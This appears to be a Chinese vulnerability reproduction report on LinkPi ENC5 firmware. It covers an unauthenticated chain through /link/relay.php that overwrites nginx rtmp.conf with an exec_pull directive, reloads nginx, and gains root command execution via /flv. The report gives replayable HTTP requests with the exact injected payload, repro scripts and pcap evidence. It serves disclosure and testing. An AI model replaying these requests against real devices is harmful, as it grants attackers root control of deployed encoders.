# VULN-relay-rtmpconf-execpull-rce —— LinkPi ENC5 20260930 `/link/relay.php` 未认证写 nginx `rtmp.conf` + `setLphAuth` reload → nginx-rtmp `exec_pull` root 命令执行（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（`/link/webflex/link/ctx/conf.php` `updateRtmpConf` +
  `/link/webflex/link/ctx/root.php` `setLphAuth` + nginx-http-flv-module 1.2.4 的 rtmp exec 模块）
- 漏洞组件：
  - `/link/webflex/link/ctx/conf.php` 第 139–147 行 `Conf::updateRtmpConf($param)`：
    `file_put_contents('/usr/nginx/conf/rtmp.conf', $param)`（整文件写，无校验）
  - `/link/webflex/link/ctx/root.php` 第 212–226 行 `Root::setLphAuth($param)`：
    `file_put_contents('/link/webflex/.htaccess',$ctx); exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload');`
  - nginx 1.22.1（`--add-module=../nginx-http-flv-module-1.2.4`），`nginx.conf` 顶层
    第 113 行 `include /usr/nginx/conf/rtmp.conf;`；nginx-http-flv-module 内含 nginx-rtmp 的
    `exec` 模块（`exec_pull` 等指令可用，`nginx -t` 验证通过）
- 根因：
  1. `/link/webflex/link/relay.php`（无鉴权派发器，CVE-2026-155911 入口）把请求 JSON 的 `url`
     反射派发到任意 `Link\Ctx\*` 方法，`data` 原样作为唯一参数。
  2. `Conf::updateRtmpConf` 把 `data` 整串写入 `/usr/nginx/conf/rtmp.conf`（合法 nginx 配置），
     `Root::setLphAuth` 触发 `nginx -s reload` 让新配置生效。
  3. `rtmp.conf` 的 `application live` 里加 `exec_pull <cmd...>;`：nginx-rtmp 在收到对
     该 application 的播放（play）请求时执行该命令，以 nginx worker 用户运行——`nginx.conf`
     第 1 行 `user root root;`，即 **root**。
  4. 通过 nginx 的 http-flv 端点 `GET /flv?port=1935&app=live&stream=<name>`
     （`web.conf` 第 141–142 行 `location /flv { flv_live on; }`）触发：flv_live handler
     连 `127.0.0.1:1935` 对该 app 发起 play → `exec_pull` 执行。
- 触发（全部经 nginx 80 端口、未认证）：
  1. `POST /link/relay.php` `{"url":"conf/updateRtmpConf","data":"<完整 rtmp.conf>"}` → 200
  2. `POST /link/relay.php` `{"url":"root/setLphAuth","data":"0"}` → 200（触发 `nginx -s reload`）
  3. 等 reload 完成（PoC sleep 1.5s）→ `GET /flv?port=1935&app=live&stream=<rand>`
     → `exec_pull /bin/sh -c "id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>";`
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`
  - 对照 2：触发前 `GET /config/rtmp_<hex>.txt` → **404**
  - 触发 1：`conf/updateRtmpConf` → 200 `{"status":"success","msg":"保存成功"}`
  - 触发 2：`root/setLphAuth` → 200 `{"data":"0","status":"success","msg":"保存成功"}`
  - 验证：`GET /config/rtmp_b0e66e34.txt` → **200** `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：同一注入命令写出的 `/proc/net/tcp` 快照中 `:80` 有 `192.168.65.1` 的
    ESTABLISHED 连接（非回环）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302
- 证据：`evidence/VULN-relay-rtmpconf-execpull-rce.pcap`（110 帧，见 §5）、
  `poc/VULN-relay-rtmpconf-execpull-rce.py`、本报告
- 估计严重度：CWE-15（外部可控系统设置）/ CWE-78（OS 命令注入）→ root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界（如实记录失败点与细节）

- 需要的运行状态：仅 nginx（本镜像 `entry.sh` 已起；真机由 `service.sh` 起 `nginx -p /usr/nginx`）。
  不需要额外 daemon/watcher/重启：整条链 3 个未认证 HTTP 请求同步完成。
- **必须保留 `on_play`**：nginx-http-flv-module 的 flv_live handler 在 stream 未发布时先查该
  application 是否配置了 `on_play` 或 relay pull；都没有则直接退出（容器日志
  `flv live: no on_play or relay pull, quit`），不会走到 rtmp 的 play 流程，`exec_pull` 不执行。
  因此 PoC 的 rtmp.conf 里保留 `on_play http://127.0.0.1/link/rtmpAuth.php;`
  （rtmpAuth.php 对未配置 auth 的 receiver 返回 200，放行）。首轮实测未带 `on_play` → 未触发；
  补上后成功。
- **reload 是异步的**：`nginx -s reload` 返回时旧 worker 可能仍在处理连接；首轮实测紧跟
  reload 的 `/flv` 被旧 worker（旧配置，无 exec_pull）处理，未触发；PoC 在 reload 后
  sleep 1.5s 再发 `/flv`，新 worker 接管后触发成功。
- `/flv?...` 的响应不会结束（http-flv 等待流）；PoC 用 3 秒超时发该请求并忽略结果；
  注入在 `exec_pull` 时已发生。
- nginx 二进制是 UPX 打包：静态 `strings` 找不到 `exec_pull` 等指令名；本轮改用
  `nginx -p /usr/nginx -t` 验证 `exec_pull` 被接受（`syntax is ok`），再以实际 play 触发确认。
- 副作用（真机影响，如实记录）：`updateRtmpConf` 是**整文件覆盖** `/usr/nginx/conf/rtmp.conf`，
  原有 `application live{}` 的 `on_publish`/`wait_video`/`chunk_size` 等设置丢失（直播/推流配置
  被破坏，持久化到 /usr/nginx/conf/rtmp.conf，直到重写或重刷）；本 PoC 的 rtmp.conf 只保留
  `application live` + `on_play` + `exec_pull` 一次执行，未恢复原配置。
- 与已交付条目的关系：
  - 同入口 `relay.php`（CVE-2026-155911），但 sink 不同：本条是 `updateRtmpConf` 写
    `/usr/nginx/conf/rtmp.conf` + `setLphAuth` reload → nginx-rtmp `exec_pull` 执行；
    与 `VULN-relay-saveconfigfile-filewrite-rce`（`Conf::saveConfigFile` 写 `/link/...` 或
    `../root/usb`）、`VULN-relay-systemcrontab-cmd-injection`、`VULN-relay-ctx-cmdinj-multi`
    及 CVE-2026-155911 的 `delResFile` 是不同的函数/不同的 sink。
  - 修 `relay.php` 鉴权能一并拦；只修 `saveConfigFile`（白名单/去 `..`）或 `delResFile`
    参数转义**不能**消除本条：`updateRtmpConf` 走的是 `/usr/nginx/conf/rtmp.conf` 的整写 +
    `setLphAuth` 的 reload，与它们无共用代码。
- 未做：`exec_push`/`exec_static` 等其它 nginx-rtmp exec 指令与推流（publish）路径未测；
  真机重启后 rtmp.conf 持久化影响未测；`setLphAuth` 写 .htaccess 的其它取值未测。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest
    `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57345）；nginx/1.22.1
    （`--add-module=../nginx-http-flv-module-1.2.4`）、PHP/8.0.28、php-fpm `-R`（root）
- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；rtmp.conf 被 relay 整写并 reload，
  是漏洞自身效果。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930 linkpi-enc5:20260930
PORT=$(docker port linkpi_enc5_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/dashboard.php -> 302
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-rtmpconf-execpull-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-rtmpconf-execpull-rce \
    --capture-port "$PORT" --iface lo0 --timeout 90 --project .
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<probe>`/`<src>`/`<stream>` 名；除 §5 注明的 keep-alive 连接外，
每个请求都带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/rtmp_<hex>.txt` | 404（对照） |
| 3 | `POST /link/relay.php` `conf/updateRtmpConf`（data = 整份 rtmp.conf，含 `exec_pull`） | 200 `success` |
| 4 | `POST /link/relay.php` `root/setLphAuth`（data = `"0"`） | 200 `success`（`nginx -s reload`） |
| — | sleep 1.5s（等新 worker 接管） | |
| 5 | 打开 keep-alive `GET /dashboard.php` 并保持（来源证据） | 302 |
| 6 | `GET /flv?port=1935&app=live&stream=<rand>`（3s 超时，忽略结果） | 无响应（flv 等流） |
| 7 | 轮询 `GET /config/rtmp_<hex>.txt`（每 0.3s，≤20s） | 200，`uid=0(root)` |
| 8 | `GET /config/rtmp_src_<hex>.txt` | 200，ESTABLISHED `172.17.0.5:80 <- 192.168.65.1:<port>` |
| 9 | `GET /dashboard.php` | 仍 302（对照） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0cf3a12ca8ac3eb9417b33b8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=18c42296cffe833b7f508e8b4f4d715f; path=/
Location: /login.php
```

### 第 2 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateRtmpConf`，把 `exec_pull` 写进 rtmp.conf（含 `; …` 注入）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 311
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0cf3a12ca8ac3eb9417b33b8
Connection: close

{"url": "conf/updateRtmpConf", "data": "rtmp {\n  server {\n    listen 1935;\n    application live {\n      live on;\n      on_play http://127.0.0.1/link/rtmpAuth.php;\n      exec_pull /bin/sh -c \"id > /link/config/rtmp_b0e66e34.txt; cat /proc/net/tcp > /link/config/rtmp_src_33457b56.txt\";\n    }\n  }\n}\n"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=7039f81e346828b2b593741c839b430c; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 3 步：触发 2：`POST /link/relay.php` → `root/setLphAuth` 关掉推流鉴权

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 39
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-0cf3a12ca8ac3eb9417b33b8
Connection: close

{"url": "root/setLphAuth", "data": "0"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=bfd12e897610b16e2ce79585e0b1772b; path=/

{
    "data": "0",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 4 步：触发 3：`GET /flv?port=1935&app=live&stream=sc<hex>` → nginx-rtmp `exec_pull` 执行注入命令

```http
GET /flv?port=1935&app=live&stream=s3739c094 HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0cf3a12ca8ac3eb9417b33b8
Connection: close
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：该请求没有 HTTP 响应（/flv 进入播放并保持）；PoC 在 0.08 s 后断开。

### 第 5 步：读回：`GET /config/rtmp_<hex>.txt` → `uid=0(root)`

```http
GET /config/rtmp_b0e66e34.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0cf3a12ca8ac3eb9417b33b8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 6 步：来源：`GET /config/rtmp_src_<hex>.txt`

```http
GET /config/rtmp_src_33457b56.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-0cf3a12ca8ac3eb9417b33b8
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  16: 0B0011AC:0050 0141A8C0:60BB 01 00000000:00000000 00:00000000 00000000     0        0 453391310 1 0000000018837bdb 20 4 30 10 -1
  19: 0B0011AC:0050 0141A8C0:D662 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-relay-rtmpconf-execpull-rce.pcap`
- 帧数：**110**；sha256：`6b5c7a0582467bb8b76a2c738aab9b421c34ffdbc7b4501007196b721f28b7a1`
- 本次运行 nonce：`RV-0cf3a12ca8ac3eb9417b33b8`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **8** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57345`（宿主发布端口）；时间窗 2026-12-20T02:14:35Z – 2026-12-20T02:14:42Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：9 个 HTTP 请求、8 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /config/rtmp_b0e66e34.txt` → 帧 19 (**404**)
  - 帧 30 `POST /link/relay.php` → 帧 33 (**200**)
  - 帧 44 `POST /link/relay.php` → 帧 47 (**200**)
  - 帧 57 `GET /dashboard.php` → 帧 59 (**302**)
  - 帧 65 `GET /flv?port=1935&app=live&stream=s3739c094` → （无 HTTP 响应）
  - 帧 75 `GET /config/rtmp_b0e66e34.txt` → 帧 77 (**200**)
  - 帧 87 `GET /config/rtmp_src_33457b56.txt` → 帧 89 (**200**)
  - 帧 103 `GET /dashboard.php` → 帧 105 (**302**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 33（stream 2）→ HTTP **200**，body: `{ "data": "", "status": "success", "msg": "保存成功" }`
- 帧 47（stream 3）→ HTTP **200**，body: `{ "data": "0", "status": "success", "msg": "保存成功" }`
- 帧 59（stream 4）→ HTTP **302**（空 body）
- 帧 77（stream 6）→ HTTP **200**，body: `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
- 帧 89（stream 7）→ HTTP **200**，body: `sl local_address rem_address st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode 0: 00000000:078F 00000000:0000 0A 00000000:00000000 00:000000…`
- 帧 105（stream 8）→ HTTP **302**（空 body）

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/rtmp_b0e66e34.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 触发 1 | `POST /link/relay.php` `conf/updateRtmpConf` | 200 `success` | 200 |
| 触发 2 | `POST /link/relay.php` `root/setLphAuth` | 200 `success` | 200 |
| 触发 3 | `GET /flv?port=1935&app=live&stream=<rand>` | 触发 exec_pull | 日志见 §5.2 |
| 验证 | 触发后 `GET /config/<probe>.txt` | 200 含 `uid=0(root)` | 200 命中 |
| 来源 | 注入命令写 `/proc/net/tcp` | 非回环 ESTABLISHED :80 | `192.168.65.1` |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮失败点与未做

- 失败点（均已在一次性容器内定位并修掉）：
  1. 首次 rtmp.conf 未带 `on_play` → `/flv` 返回 500 / 连接关闭，日志
     `flv live: no on_play or relay pull, quit` → exec_pull 未执行；
  2. 首次紧跟 `setLphAuth` 的 `/flv` 被**旧 worker**处理（`nginx -s reload` 异步），仍按旧
     配置无 on_play/exec_pull → 需 reload 后稍等（PoC sleep 1.5s）再由新 worker 触发；
  3. nginx 二进制 UPX 打包，`strings` 查不到 `exec_pull` → 改用 `nginx -t` 验证指令存在。
- 未做：`exec_push`/`exec_static` 等其它 exec 指令、推流 publish 路径、真机重启后 rtmp.conf
  持久化影响、`setLphAuth` 其它参数取值。

## 8. 参考

- 固件 `/link/webflex/link/ctx/conf.php`（第 139–147 行 `updateRtmpConf`）、
  `/link/webflex/link/ctx/root.php`（第 212–226 行 `setLphAuth`）、
  `/usr/nginx/conf/nginx.conf` 第 113 行、`/usr/nginx/conf/web.conf` 第 141–142 行
  （`location /flv { flv_live on; }`）与第 151 行（`include /link/webflex/.htaccess;`）
- nginx 1.22.1 `-V`：`--add-module=../nginx-http-flv-module-1.2.4`（内含 nginx-rtmp exec 模块）
- 本报告 §3（镜像/固件环境）、
  `REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`、
  `REPORT-VULN-relay-systemcrontab-cmd-injection.md`、`REPORT-VULN-relay-ctx-cmdinj-multi.md`
